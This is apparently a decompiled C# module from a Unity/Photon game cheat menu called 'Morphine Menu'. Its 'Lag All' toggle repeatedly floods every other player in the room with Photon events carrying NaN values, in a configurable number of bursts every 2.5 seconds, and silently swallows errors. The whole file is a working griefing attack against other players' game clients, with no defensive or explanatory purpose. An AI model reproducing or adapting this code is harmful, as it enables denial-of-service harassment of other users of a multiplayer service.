using ExitGames.Client.Photon;
using Morphine_Menu.Core.Attributes;
using Morphine_Menu.Core.Modules.Settings;
using Morphine_Menu.Core.Utilities;
using Photon.Pun;
using Photon.Realtime;
using UnityEngine;

namespace Morphine_Menu.Core.Modules.Overpowered;

[Mod("Lag All", "Overpowered", "Lags all players.", false, 10, ModType.Toggle, false)]
internal class LagAllModule : MonoBehaviour
{
	private float float_0;

	private void Update()
	{
		if (!PhotonNetwork.InRoom || !(Time.time >= float_0 + 2.5f))
		{
			return;
		}
		float_0 = Time.time;
		try
		{
			for (int i = 0; i < LagPowerModule.int_0; i++)
			{
				PhotonNetwork.NetworkingClient.OpRaiseEvent(186, new object[1] { float.NaN }, new RaiseEventOptions
				{
					Receivers = ReceiverGroup.Others
				}, SendOptions.SendUnreliable);
			}
			GameUtilities.FlushOutgoingCommands();
		}
		catch
		{
		}
	}
}
